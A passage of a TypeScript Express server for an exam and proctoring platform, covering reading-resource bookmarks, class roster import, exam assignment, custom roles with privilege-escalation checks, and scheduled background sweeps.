  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });
  if (!db.data!.resourceBookmarks.some((bm) => bm.bookId === book.id && bm.candidateId === user.id)) {
    const bookmark: ResourceBookmark = { id: nanoid(10), tenantId: user.tenantId, bookId: book.id, candidateId: user.id, createdAt: now() };
    db.data!.resourceBookmarks.push(bookmark);
    await db.upsert("resourceBookmarks", bookmark);
  }
  res.json({ ok: true, bookmarked: true });
});

app.delete("/api/books/:id/bookmark", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });
  const bookmark = db.data!.resourceBookmarks.find((b) => b.bookId === req.params.id && b.candidateId === user.id);
  if (bookmark) {
    db.data!.resourceBookmarks = db.data!.resourceBookmarks.filter((b) => b.id !== bookmark.id);
    await db.remove("resourceBookmarks", bookmark.id);
  }
  res.json({ ok: true, bookmarked: false });
});

app.post("/api/books/:id/rating", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Resource not found." });
  const score = Math.round(Number(req.body?.score));
  if (!Number.isFinite(score) || score < 1 || score > 5) return res.status(400).json({ error: "score must be between 1 and 5." });
  const comment = typeof req.body?.comment === "string" ? req.body.comment.trim().slice(0, 500) : undefined;

  let rating = db.data!.resourceRatings.find((r) => r.bookId === book.id && r.candidateId === user.id);
  if (rating) {
    rating.score = score; rating.comment = comment;
  } else {
    rating = { id: nanoid(10), tenantId: user.tenantId, bookId: book.id, candidateId: user.id, score, comment, createdAt: now() };
    db.data!.resourceRatings.push(rating);
  }
  await db.upsert("resourceRatings", rating);
  res.json({ rating, ...ratingSummary(book.id) });
});

app.post("/api/books/:id/progress", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const book = db.data!.books.find((b) => b.id === req.params.id && b.tenantId === user.tenantId);
  if (!book || (user.role === "candidate" && !studentCanSeeBook(book, user))) return res.status(404).json({ error: "Book not found." });
  const currentPage = Math.max(0, Math.min(book.totalPages, Math.round(Number(req.body?.currentPage))));
  if (!Number.isFinite(currentPage)) return res.status(400).json({ error: "currentPage must be a number." });
  let progress = db.data!.readingProgress.find((p) => p.bookId === book.id && p.candidateId === user.id);
  if (progress) {
    progress.currentPage = currentPage;
    progress.updatedAt = now();
  } else {
    progress = { id: nanoid(10), tenantId: user.tenantId, bookId: book.id, candidateId: user.id, currentPage, updatedAt: now() };
    db.data!.readingProgress.push(progress);
  }
  await db.upsert("readingProgress", progress);
  res.json({ progress });
});

app.post("/api/admin/classes/:id/members", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === tenantId);
  if (!cls) return res.status(404).json({ error: "Class not found." });
  const ids: string[] = Array.isArray(req.body?.candidateIds) ? req.body.candidateIds : [];
  let enrolled = 0;
  const toNotify: Registration[] = [];
  for (const id of ids) {
    if (db.data!.users.some((u) => u.id === id && u.tenantId === tenantId && u.role === "candidate")) {
      // Joins the class and is auto-registered for every exam this class already has assigned
      const regs = addStudentToClass(cls, id, db.data!.registrations, tenantId ?? undefined, now());
      toNotify.push(...regs);
      enrolled += regs.length;
    }
  }
  await db.upsert("classes", cls);
  for (const r of toNotify) await db.upsert("registrations", r);
  void notifyRegisteredMany(toNotify); // a student added after the exam was sent still hears about it
  res.json({ ok: true, members: cls.memberIds.length, enrolled });
});

app.delete("/api/admin/classes/:id/members/:candidateId", requirePermission("students.manage"), async (req, res) => {
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === currentTenantId(req));
  if (!cls) return res.status(404).json({ error: "Class not found." });
  cls.memberIds = cls.memberIds.filter((m) => m !== req.params.candidateId);
  await db.upsert("classes", cls);
  res.json({ ok: true });
});

// Import a student list into a class roster: matches existing students by email
// (added if not already a member), creates a new account for any unmatched row
// (same as /admin/candidates/bulk), and — since this is an ongoing sync, not a
// one-time add — removes any current member whose email isn't in this import.
// Removing only ever edits this class's memberIds; it never deletes the
// underlying account or touches any other class/registration.
app.post("/api/admin/classes/:id/import", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === tenantId);
  if (!cls) return res.status(404).json({ error: "Class not found." });
  type Row = { name?: string; email?: string; studentClass?: string; gender?: string; age?: unknown; phone?: string };
  const rows: Row[] = Array.isArray(req.body?.rows) ? req.body.rows : [];

  const created: { name: string; email: string; tempPassword: string }[] = [];
  const createdUsers: User[] = [];
  const matchedIds: string[] = [];
  const skipped: { email: string; reason: string }[] = [];
  const seenEmails = new Set<string>();

  for (const row of rows.slice(0, 1000)) {
    const name = (row?.name ?? "").trim();
    const email = (row?.email ?? "").trim();
    if (!email || !email.includes("@")) { skipped.push({ email: email || "(blank)", reason: "Invalid email" }); continue; }
    const emailLower = email.toLowerCase();
    if (seenEmails.has(emailLower)) { skipped.push({ email, reason: "Duplicate in file" }); continue; }
    seenEmails.add(emailLower);

    // Emails are unique platform-wide (see the tenant-retrofit login design),
    // so a match belonging to a DIFFERENT tenant is a real account that
    // exists — it must never be silently pulled into this tenant's class or
    // exams, and a new account can't be created with that same email either.
    const existingUser = db.data!.users.find((u) => u.email.toLowerCase() === emailLower);
    if (existingUser) {
      if (existingUser.tenantId !== tenantId) { skipped.push({ email, reason: "Email already registered to another account" }); continue; }
      if (existingUser.role !== "candidate") { skipped.push({ email, reason: "Not a student account" }); continue; }
      matchedIds.push(existingUser.id);
      continue;
    }
    if (!name) { skipped.push({ email, reason: "New student needs a name" }); continue; }
    // Checked per-row (not once before the loop) since each accepted new
    // student changes the count the next row is checked against.
    const limitError = checkUsageLimit(tenantId, "students");
    if (limitError) { skipped.push({ email, reason: "Plan limit reached — " + limitError }); continue; }
    const tempPassword = "dti-" + nanoid(14);
    const ageNum = Number(row?.age);
    const user: User = {
      id: nanoid(10), tenantId: tenantId ?? undefined, email, passwordHash: await bcrypt.hash(tempPassword, BCRYPT_COST), name, role: "candidate",
      gender: typeof row?.gender === "string" && row.gender.trim() ? row.gender.trim() : undefined,
      age: row?.age !== undefined && row?.age !== "" && Number.isFinite(ageNum) ? ageNum : undefined,
      studentClass: typeof row?.studentClass === "string" && row.studentClass.trim() ? row.studentClass.trim() : (cls.name || undefined),
      phone: typeof row?.phone === "string" && row.phone.trim() ? encryptString(row.phone.trim()) : undefined,
      mustChangePassword: true,
    };
    db.data!.users.push(user);
    createdUsers.push(user);
    created.push({ name, email, tempPassword });
    matchedIds.push(user.id);
  }
  for (const user of createdUsers) await db.upsert("users", user);

  // Reconcile membership to exactly this import's matched set.
  const newMemberSet = new Set(matchedIds);
  const previousMembers = new Set(cls.memberIds);
  const toAdd = matchedIds.filter((id) => !previousMembers.has(id));
  const removed = cls.memberIds
    .filter((id) => !newMemberSet.has(id))
    .map((id) => { const u = db.data!.users.find((x) => x.id === id); return { id, name: u?.name ?? "Unknown", email: u?.email ?? "" }; });

  // Each new member joins and is signed up for the exams the class already has (saved and announced, same as adding by hand).
  const newRegs: Registration[] = [];
  for (const id of toAdd) newRegs.push(...addStudentToClass(cls, id, db.data!.registrations, tenantId ?? undefined, now()));
  const enrolled = newRegs.length;
  cls.memberIds = cls.memberIds.filter((id) => newMemberSet.has(id));
  await db.upsert("classes", cls);
  for (const r of newRegs) await db.upsert("registrations", r);
  void notifyRegisteredMany(newRegs);

  const addedExisting = toAdd.length - created.length;
  if (created.length || addedExisting || removed.length) {
    await recordAudit(req, "class.roster_synced", `${cls.name}: +${created.length} new, +${addedExisting} existing, -${removed.length}`);
  }

  res.json({ created, addedExisting, removed, skipped, enrolled, memberCount: cls.memberIds.length });

  // Onboarding emails for newly created accounts only — matched existing
  // students already have a real password and don't need a new setup link.
  // Sent after responding so a large roster can't stall the request (see the
  // identical pattern in /admin/candidates/bulk).
  for (const c of created) {
    try {
      const user = createdUsers.find((u) => u.email === c.email)!;
      const setupUrl = `${env.appUrl}/setup-password?token=${passwordSetupToken(user.id)}`;
      const mail = setupLinkEmail(c.name, c.email, setupUrl);
      await sendMail(c.email, mail.subject, mail.text, mail.html);
    } catch (e) {
      logger.error({ err: e, email: c.email }, "class-import invitation email failed");
    }
  }
});

// Assign an exam to the whole class at a scheduled time → confirmed registrations for every member.
app.post("/api/admin/classes/:id/assign-exam", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const cls = db.data!.classes.find((c) => c.id === req.params.id && c.tenantId === tenantId);
  if (!cls) return res.status(404).json({ error: "Class not found." });
  const exam = db.data!.exams.find((e) => e.id === req.body?.examId && e.tenantId === tenantId);
  if (!exam) return res.status(400).json({ error: "Exam not found." });
  if (cls.memberIds.length === 0) return res.status(400).json({ error: "Add students to the class first." });
  const scheduledStart = req.body?.scheduledStart ? new Date(req.body.scheduledStart).toISOString() : null;

  const toNotify: Registration[] = [];
  const touched: Registration[] = []; // every registration changed here, announced or not
  for (const cid of cls.memberIds) {
    let reg = db.data!.registrations.find((r) => r.examId === exam.id && r.candidateId === cid);
    if (!reg) {
      reg = { id: nanoid(10), tenantId: tenantId ?? undefined, examId: exam.id, candidateId: cid, status: "registered", approval: "confirmed", scheduledStart, systemCheckPassed: false, createdAt: now() };
      db.data!.registrations.push(reg);
    } else {
      reg.approval = "confirmed";
      reg.scheduledStart = scheduledStart;
      touched.push(reg);
      if (reg.status === "submitted") continue; // already sat it — nothing to announce
      reg.status = "registered";
    }
    if (!touched.includes(reg)) touched.push(reg);
    toNotify.push(reg);
  }
  cls.assignments.push({ examId: exam.id, scheduledStart, assignedAt: now() });
  await db.upsert("classes", cls);
  for (const r of touched) await db.upsert("registrations", r);
  void notifyRegisteredMany(toNotify); // email each student that the exam was sent to them
  await recordAudit(req, "class.exam_assigned", `${exam.title} → ${cls.name}${scheduledStart ? ` @ ${new Date(scheduledStart).toLocaleString()}` : ""}`);
  res.json({ ok: true, assigned: cls.memberIds.length });
});

// ---- admin: Team (staff accounts & roles) ----
const STAFF_ROLES = ["admin", "facilitator", "proctor"];

// Batch 10 of the permission migration: the Team account-management routes
// themselves, migrated to the same roles.team_manage key already used by the
// custom-role assignment endpoint below. All were requireRole("admin") alone
// (zero ambiguity), and the internal safety rails — can't grant yourself
// admin, can't demote/remove the last admin — live inside each handler and
// are untouched by this change.
app.get("/api/admin/team", requirePermission("roles.team_manage"), (req, res) => {
  const tenantId = currentTenantId(req);
  const team = db.data!.users
    .filter((u) => u.role !== "candidate" && u.tenantId === tenantId)
    .map((u) => ({ id: u.id, name: u.name, email: u.email, role: u.role, customRoleId: u.customRoleId ?? null, roleExpiresAt: u.roleExpiresAt ?? null }))
    .sort((a, b) => a.name.localeCompare(b.name));
  res.json({ team });
});

app.post("/api/admin/team", requirePermission("roles.team_manage"), validate(teamCreateSchema), async (req, res) => {
  const { name, email, password, role } = req.body as { name: string; email: string; password: string; role: "admin" | "facilitator" | "proctor" };
  const tenantId = currentTenantId(req);
  // Granting the admin role stays an actual-admin-only action: roles.team_manage
  // can now be held by a non-admin via a custom role (unlike before this
  // endpoint was requireRole("admin") alone), and that must not become a path
  // for a facilitator/proctor to mint themselves or anyone else a full admin.
  if (role === "admin" && currentUser(req)!.role !== "admin") {
    return res.status(403).json({ error: "Only administrators can grant the admin role." });
  }
  if (db.data!.users.some((u) => u.email.toLowerCase() === String(email).trim().toLowerCase())) {
    return res.status(409).json({ error: "An account with that email already exists." });
  }
  const limitError = checkUsageLimit(tenantId, "staff");
  if (limitError) return res.status(403).json({ error: limitError });
  const user = { id: nanoid(10), tenantId: tenantId ?? undefined, email: String(email).trim(), passwordHash: await bcrypt.hash(String(password), BCRYPT_COST), name: String(name).trim(), role };
  db.data!.users.push(user);
  await db.upsert("users", user);
  await recordAudit(req, "team.invited", `${user.name} <${user.email}> · ${role}`);
  res.json({ user: { id: user.id, name: user.name, email: user.email, role: user.role } });
});

app.patch("/api/admin/team/:id", requirePermission("roles.team_manage"), async (req, res) => {
  const actor = currentUser(req)!;
  const tenantId = currentTenantId(req);
  const u = db.data!.users.find((x) => x.id === req.params.id && x.tenantId === tenantId && x.role !== "candidate");
  if (!u) return res.status(404).json({ error: "Staff member not found." });
  const role = req.body?.role;
  if (!STAFF_ROLES.includes(role)) return res.status(400).json({ error: "Invalid role." });
  if (u.id === actor.id && role !== "admin") return res.status(400).json({ error: "You can't change your own admin role." });
  // Same actual-admin-only rule as the invite endpoint above (see comment
  // there) — granting admin is not something a custom role can hand out.
  if (role === "admin" && actor.role !== "admin") {
    return res.status(403).json({ error: "Only administrators can grant the admin role." });
  }
  if (u.role === "admin" && role !== "admin" && db.data!.users.filter((x) => x.role === "admin" && x.tenantId === tenantId).length <= 1) {
    return res.status(400).json({ error: "There must be at least one admin." });
  }
  u.role = role;
  await db.upsert("users", u);
  await recordAudit(req, "team.role_changed", `${u.name} → ${role}`);
  res.json({ ok: true });
});

app.delete("/api/admin/team/:id", requirePermission("roles.team_manage"), async (req, res) => {
  const actor = currentUser(req)!;
  const tenantId = currentTenantId(req);
  const u = db.data!.users.find((x) => x.id === req.params.id && x.tenantId === tenantId && x.role !== "candidate");
  if (!u) return res.status(404).json({ error: "Staff member not found." });
  if (u.id === actor.id) return res.status(400).json({ error: "You can't remove your own account." });
  if (u.role === "admin" && db.data!.users.filter((x) => x.role === "admin" && x.tenantId === tenantId).length <= 1) {
    return res.status(400).json({ error: "There must be at least one admin." });
  }
  db.data!.users = db.data!.users.filter((x) => x.id !== u.id);
  await db.remove("users", u.id);
  await recordAudit(req, "team.removed", `${u.name} <${u.email}>`);
  res.json({ ok: true });
});

// ---- admin: Roles & Permissions ----
// Additive layer on top of Team above: existing requireRole("admin") endpoints
// (and every other requireRole()/requireRoles() gate in this file) are untouched.
// These new endpoints are the first — and so far only — consumers of
// requirePermission(), which checks a user's base-role bundle plus whatever
// their assigned CustomRole grants (see server/auth.ts, shared/permissions.ts).

function badPermissionKeys(keys: string[]): string[] {
  return keys.filter((k) => !isPermissionKey(k));
}

/** True if assigning `parentId` as roleId's parent would create (or extend) a cycle. */
function roleParentCycles(roleId: string, parentId: string | null | undefined, tenantId: string | undefined): boolean {
  if (!parentId) return false;
  let cur: string | null | undefined = parentId;
  const seen = new Set<string>();
  while (cur) {
    if (cur === roleId) return true;
    if (seen.has(cur)) return true;
    seen.add(cur);
    if (parseSystemParentId(cur)) return false; // system roles terminate the chain
    cur = db.data!.customRoles.find((r) => r.id === cur && r.tenantId === tenantId)?.parentRoleId ?? null;
  }
  return false;
}

app.get("/api/admin/permissions", requirePermission("roles.view"), (_req, res) => {
  res.json({ permissions: PERMISSIONS, systemRoles: SYSTEM_ROLE_PERMISSIONS });
});

app.get("/api/admin/roles", requirePermission("roles.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const memberCounts = new Map<string, number>();
  for (const u of db.data!.users) {
    if (u.tenantId === tenantId && u.customRoleId) memberCounts.set(u.customRoleId, (memberCounts.get(u.customRoleId) ?? 0) + 1);
  }
  const roles = db.data!.customRoles
    .filter((r) => r.tenantId === tenantId)
    .map((r) => ({ ...r, memberCount: memberCounts.get(r.id) ?? 0 }))
    .sort((a, b) => a.name.localeCompare(b.name));
  res.json({ roles });
});

app.post("/api/admin/roles", requirePermission("roles.manage"), validate(customRoleCreateSchema), async (req, res) => {
  const { name, description, permissions, parentRoleId, scope } = req.body as {
    name: string; description?: string; permissions: string[]; parentRoleId?: string | null; scope?: CustomRole["scope"];
  };
  const tenantId = currentTenantId(req);
  const bad = badPermissionKeys(permissions);
  if (bad.length) return res.status(400).json({ error: `Unknown permission key(s): ${bad.join(", ")}` });
  if (parentRoleId && !parseSystemParentId(parentRoleId) && !db.data!.customRoles.some((r) => r.id === parentRoleId && r.tenantId === tenantId)) {
    return res.status(400).json({ error: "Parent role not found." });
  }
  if (db.data!.customRoles.some((r) => r.tenantId === tenantId && r.name.toLowerCase() === name.trim().toLowerCase())) {
    return res.status(409).json({ error: "A role with that name already exists." });
  }
  const actor = currentUser(req)!;
  // Ceiling check — see permissionOverreach() in auth.ts.
  const grantedPerms = [...permissions, ...(parentRoleId ? resolveCustomRolePermissions(parentRoleId, tenantId ?? undefined) : [])] as PermissionKey[];
  const overreach = permissionOverreach(actor, grantedPerms);
  if (overreach.length) return res.status(403).json({ error: `You can't grant permission(s) you don't have: ${overreach.join(", ")}` });
  const role: CustomRole = {
    id: nanoid(10), tenantId: tenantId ?? undefined, name: name.trim(), description: description?.trim() || undefined,
    permissions: Array.from(new Set(permissions)), parentRoleId: parentRoleId || null, scope: scope ?? null,
    createdAt: now(), updatedAt: now(), createdBy: actor.name,
  };
  db.data!.customRoles.push(role);
  await db.upsert("customRoles", role);
  await recordAudit(req, "role.created", `${role.name} (${role.permissions.length} permissions)`);
  res.json({ role });
});

app.patch("/api/admin/roles/:id", requirePermission("roles.manage"), validate(customRoleUpdateSchema), async (req, res) => {
  const tenantId = currentTenantId(req);
  const role = db.data!.customRoles.find((r) => r.id === req.params.id && r.tenantId === tenantId);
  if (!role) return res.status(404).json({ error: "Role not found." });
  const { name, description, permissions, parentRoleId, scope } = req.body as Partial<{
    name: string; description?: string; permissions: string[]; parentRoleId?: string | null; scope?: CustomRole["scope"];
  }>;
  if (permissions) {
    const bad = badPermissionKeys(permissions);
    if (bad.length) return res.status(400).json({ error: `Unknown permission key(s): ${bad.join(", ")}` });
  }
  if (parentRoleId) {
    if (!parseSystemParentId(parentRoleId) && !db.data!.customRoles.some((r) => r.id === parentRoleId && r.tenantId === tenantId)) {
      return res.status(400).json({ error: "Parent role not found." });
    }
    if (roleParentCycles(role.id, parentRoleId, tenantId ?? undefined)) return res.status(400).json({ error: "That would create a circular inheritance chain." });
  }
  if (name && db.data!.customRoles.some((r) => r.id !== role.id && r.tenantId === tenantId && r.name.toLowerCase() === name.trim().toLowerCase())) {
    return res.status(409).json({ error: "A role with that name already exists." });
  }
  // Ceiling check against the resulting (post-update) permission set — see
  // permissionOverreach() in auth.ts.
  {
    const actor = currentUser(req)!;
    const effectivePerms = (permissions !== undefined ? permissions : role.permissions) as PermissionKey[];
    const effectiveParent = parentRoleId !== undefined ? parentRoleId : role.parentRoleId;
    const grantedPerms = [...effectivePerms, ...(effectiveParent ? resolveCustomRolePermissions(effectiveParent, tenantId ?? undefined) : [])];
    const overreach = permissionOverreach(actor, grantedPerms);
    if (overreach.length) return res.status(403).json({ error: `You can't grant permission(s) you don't have: ${overreach.join(", ")}` });
  }
  const beforePerms = role.permissions;
  if (name !== undefined) role.name = name.trim();
  if (description !== undefined) role.description = description.trim() || undefined;
  if (permissions !== undefined) role.permissions = Array.from(new Set(permissions));
  if (parentRoleId !== undefined) role.parentRoleId = parentRoleId || null;
  if (scope !== undefined) role.scope = scope ?? null;
  role.updatedAt = now();
  await db.upsert("customRoles", role);
  const added = permissions ? permissions.filter((p) => !beforePerms.includes(p)) : [];
  const removed = permissions ? beforePerms.filter((p) => !permissions.includes(p)) : [];
  await recordAudit(req, "role.updated", `${role.name}${added.length ? ` +${added.length}` : ""}${removed.length ? ` -${removed.length}` : ""} permission(s)`);
  res.json({ role });
});

app.post("/api/admin/roles/:id/clone", requirePermission("roles.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const src = db.data!.customRoles.find((r) => r.id === req.params.id && r.tenantId === tenantId);
  if (!src) return res.status(404).json({ error: "Role not found." });
  const actor = currentUser(req)!;
  let name = `${src.name} (copy)`;
  let n = 2;
  while (db.data!.customRoles.some((r) => r.tenantId === tenantId && r.name.toLowerCase() === name.toLowerCase())) { name = `${src.name} (copy ${n})`; n++; }
  const role: CustomRole = {
    id: nanoid(10), tenantId: tenantId ?? undefined, name, description: src.description, permissions: [...src.permissions],
    parentRoleId: src.parentRoleId ?? null, scope: src.scope ?? null, createdAt: now(), updatedAt: now(), createdBy: actor.name,
  };
  db.data!.customRoles.push(role);
  await db.upsert("customRoles", role);
  await recordAudit(req, "role.cloned", `${src.name} → ${role.name}`);
  res.json({ role });
});

app.delete("/api/admin/roles/:id", requirePermission("roles.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const role = db.data!.customRoles.find((r) => r.id === req.params.id && r.tenantId === tenantId);
  if (!role) return res.status(404).json({ error: "Role not found." });
  const members = db.data!.users.filter((u) => u.tenantId === tenantId && u.customRoleId === role.id);
  if (members.length) return res.status(400).json({ error: `${members.length} team member(s) still have this role assigned. Reassign them first.` });
  if (db.data!.customRoles.some((r) => r.tenantId === tenantId && r.parentRoleId === role.id)) {
    return res.status(400).json({ error: "Another role inherits from this one. Update that role's parent first." });
  }
  db.data!.customRoles = db.data!.customRoles.filter((r) => r.id !== role.id);
  await db.remove("customRoles", role.id);
  await recordAudit(req, "role.deleted", role.name);
  res.json({ ok: true });
});

app.patch("/api/admin/team/:id/custom-role", requirePermission("roles.team_manage"), validate(roleAssignSchema), async (req, res) => {
  const tenantId = currentTenantId(req);
  const u = db.data!.users.find((x) => x.id === req.params.id && x.tenantId === tenantId && x.role !== "candidate");
  if (!u) return res.status(404).json({ error: "Staff member not found." });
  const { customRoleId, expiresAt } = req.body as { customRoleId: string | null; expiresAt?: string | null };
  if (customRoleId && !db.data!.customRoles.some((r) => r.id === customRoleId && r.tenantId === tenantId)) {
    return res.status(400).json({ error: "Role not found." });
  }
  // Ceiling check: assigning a role that grants more than the actor themselves
  // currently holds is a privilege-escalation path — whether the target is
  // someone else or (critically) the actor's own account, which this endpoint
  // otherwise allows with no self-assignment guard at all. See auth.ts.
  if (customRoleId) {
    const actor = currentUser(req)!;
    const overreach = permissionOverreach(actor, resolveCustomRolePermissions(customRoleId, tenantId ?? undefined));
    if (overreach.length) return res.status(403).json({ error: "You can't assign a role that grants permissions you don't have." });
  }
  u.customRoleId = customRoleId || null;
  u.roleExpiresAt = customRoleId ? (expiresAt || null) : null;
  await db.upsert("users", u);
  const roleName = customRoleId ? db.data!.customRoles.find((r) => r.id === customRoleId && r.tenantId === tenantId)?.name : null;
  await recordAudit(
    req, "team.custom_role_assigned",
    customRoleId
      ? `${u.name} → ${roleName}${u.roleExpiresAt ? ` (until ${new Date(u.roleExpiresAt).toLocaleDateString()})` : ""}`
      : `${u.name} → (cleared)`
  );
  res.json({ ok: true });
});

// Liveness: process is up. Readiness: storage is reachable (for load-balancer probes).
app.get("/api/health", (_req, res) => res.json({ ok: true, uptime: process.uptime(), ...(hasInstanceConflict() ? { instanceConflict: true } : {}) }));
app.get("/api/ready", async (_req, res) => {
  if (hasInstanceConflict()) return res.status(503).json({ ok: false });
  try {
    await db.ping();
    res.json({ ok: true, backend: db.backendKind() });
  } catch {
    res.status(503).json({ ok: false });
  }
});

// Unknown API routes return JSON (not the SPA shell).
app.use("/api", (_req, res) => res.status(404).json({ error: "Not found" }));

// SPA fallback (production single-origin): non-API routes return index.html.
// Never cache it, so a redeploy is picked up on the next page load.
// Permissions-Policy explicitly allows camera + microphone so cPanel/Apache
// cannot override it with a restrictive default that breaks the webcam check-in.
// Must also include geolocation (it was dropped here before — res.setHeader()
// replaces rather than merges with the geolocation=(self) the permissionsPolicy
// middleware above already set, so every actual page load was silently losing
// it and breaking geofencing, even though both server/security.ts and
// public/.htaccess correctly grant it).
if (servingSpa) {
  app.get(/^\/(?!api\/).*/, (_req, res) => {
    res.setHeader("Cache-Control", "no-cache, no-store, must-revalidate");
    res.setHeader("Permissions-Policy", "geolocation=(self), camera=*, microphone=*");
    res.sendFile(path.join(distDir, "index.html"));
  });
}

// Centralized error handler — last middleware. Logs the full error, returns a
// safe message (details only outside production).
app.use((err: Error, req: Request, res: Response, _next: (e?: unknown) => void) => {
  logger.error({ err, method: req.method, url: req.url }, "unhandled request error");
  if (res.headersSent) return;
  res.status(500).json({ error: env.isProd ? "Internal server error" : err.message });
});

assertProductionEnv();
if (env.jwtIsDefault) {
  logger.warn("⚠️  JWT_SECRET is not set — using a random per-process key, so all sessions reset on every restart. Set a strong, unique JWT_SECRET on this host for stable sessions.");
}
// Claim before restoring the mirror or running migrations so a second process
// cannot change state or become ready with a stale view of active exams.
let stopOnLockLoss = () => {};
if (!await claimInstanceLock(() => stopOnLockLoss())) {
  throw new Error("Another Oriole process holds the PostgreSQL instance lock. Only one process may serve this database.");
}
try {
  await initDb();
  if (hasInstanceConflict()) throw new Error("Lost the PostgreSQL instance lock during startup.");
} catch (error) {
  await releaseInstanceLock();
  throw error;
}
scheduleRetention();
scheduleBackup();
scheduleReliability({ dispatchWebhook, sendMail, sendSms, attemptDeadlineMs });
// Verify SMTP at startup so misconfiguration shows up immediately in the log.
if (env.isProd && !mailerStatus().live) {
  logger.error("✉️  MAIL_TRANSPORT is not 'smtp' — NO email is being delivered (welcome/invite and password-reset emails are only logged to the in-app outbox). Set MAIL_TRANSPORT=smtp plus SMTP_HOST/PORT/USER/PASS/MAIL_FROM.");
}
verifySmtp().then(({ ok, error }) => {
  if (!ok) logger.warn({ error }, "⚠️  SMTP verification failed — check SMTP_HOST/PORT/USER/PASS");
  else if (env.isProd) logger.info("✔ SMTP connection verified");
}).catch(() => {});

// One-time data cleanup: physically delete the historical "Fullscreen Exit"
// false positives the app used to record when finishing an exam (see cleanEvents).
// Runs once on boot and is idempotent — once the phantom events are gone, a later
// boot finds nothing to remove.
async function purgePhantomFullscreenFlags() {
  const submitted = db.data!.attempts.filter((a) => a.status === "submitted" && a.submittedAt);
  if (submitted.length === 0) return;
  const evMap = await proctorStore.forAttempts(submitted.map((a) => a.id));
  const ids: string[] = [];
  for (const a of submitted) {
    const cutoff = new Date(a.submittedAt!).getTime() - 2000;
    for (const e of evMap.get(a.id) ?? []) {
      if (isLegacyTeardownFlag(e, cutoff)) ids.push(e.id);
    }
  }
  if (ids.length) {
    await proctorStore.removeByIds(ids);
    logger.info({ removed: ids.length }, "purged phantom fullscreen-exit flags");
  }
}
void purgePhantomFullscreenFlags().catch((e) => logger.error({ err: e }, "phantom fullscreen-exit purge failed"));

// Hard close: periodically auto-submit any in-progress attempt past its deadline,
// so an exam ends server-side even if the candidate's browser never submits it.
async function autoSubmitOverdue() {
  const nowMs = Date.now();
  const overdue = db.data!.attempts.filter((a) => a.status === "in_progress" && nowMs > attemptDeadlineMs(a));
  let failed = 0;
  for (const attempt of overdue) {
    try {
      if (await finalizeAttempt(attempt, { overdue: true })) logger.info({ attemptId: attempt.id }, "auto-submitted overdue attempt (hard close)");
    } catch (err) {
      failed++;
      logger.error({ err, attemptId: attempt.id }, "overdue attempt will be retried");
    }
  }
  if (failed) throw new Error(`Failed to auto-submit ${failed} attempts`);
}

function trackedSweep(jobName: string, run: () => Promise<unknown>, failLog: string) {
  const t0 = performance.now();
  return run()
    .then(() => recordJobRun(jobName, true, performance.now() - t0))
    .catch((e) => {
      recordJobRun(jobName, false, performance.now() - t0, e instanceof Error ? e.message : String(e));
      logger.error({ err: String(e) }, failLog);
    });
}
let sweepingOverdue = false;
const autoSubmitTimer = setInterval(() => {
  if (sweepingOverdue) return;
  sweepingOverdue = true;
  void trackedSweep("autoSubmitOverdue", autoSubmitOverdue, "auto-submit sweep failed")
    .finally(() => { sweepingOverdue = false; });
}, 60_000);
autoSubmitTimer.unref?.();

// Geofence exit-policy sweep: a candidate's browser reports GPS on its own schedule
// (geofenceCheckIntervalSec), so a client that simply stops pinging while outside every
// approved area could otherwise dodge the exit policy forever. This independently
// re-checks every in-progress attempt with an open outside-period against its exam's
// grace period, so the policy still applies even without a fresh ping.
async function sweepGeofenceViolations() {
  const candidates = db.data!.attempts.filter((a) => a.status === "in_progress" && a.geofenceOutsideSince);
  for (const attempt of candidates) {
    const exam = db.data!.exams.find((e) => e.id === attempt.examId);
    if (!exam?.lockdown?.requireGeofence || !exam.lockdown.geofenceContinuousMonitoring) continue;
    await applyGeofencePolicy(attempt, exam);
  }
}
const geofenceSweepTimer = setInterval(() => {
  void trackedSweep("geofenceSweep", sweepGeofenceViolations, "geofence sweep failed");
}, 30_000);
geofenceSweepTimer.unref?.();

// Send 24h / 1h "starting soon" reminders for confirmed upcoming exams.
const reminderTimer = setInterval(() => {
  void trackedSweep("examReminders", sendExamReminders, "reminder sweep failed");
}, 300_000);
reminderTimer.unref?.();

// Send the daily/weekly admin summary digest when due (checked hourly).
const digestTimer = setInterval(() => {
  void trackedSweep("adminDigest", digestSweep, "digest sweep failed");
}, 3_600_000);
digestTimer.unref?.();

const reportTimer = setInterval(() => {
  void trackedSweep("scheduledReports", reportSweep, "report sweep failed");
}, 3_600_000);
reportTimer.unref?.();

const sessionPruneTimer = setInterval(() => {
  void trackedSweep("pruneAuthSessions", async () => { await pruneAuthSessions(); }, "session prune failed");
}, 3_600_000);
sessionPruneTimer.unref?.();
void trackedSweep("pruneAuthSessions", async () => { await pruneAuthSessions(); }, "session prune failed");

const maintenanceWindowTimer = setInterval(() => {
  void trackedSweep("maintenanceWindow", maintenanceWindowSweep, "maintenance window sweep failed");
}, 60_000);
maintenanceWindowTimer.unref?.();

const server = app.listen(PORT, () => {
  logger.info({ port: PORT, backend: db.backendKind(), env: process.env.NODE_ENV ?? "development", encryptionAtRest: encryptionEnabled() },
    `🛡️  Oriole API listening on http://localhost:${PORT}`);
});

// Graceful shutdown: stop accepting connections, flush timers, close the DB pool.
let shuttingDown = false;
async function shutdown(signal: string) {
  if (shuttingDown) return;
  shuttingDown = true;
  logger.info({ signal }, "shutting down");
  stopRetention();
  stopBackup();
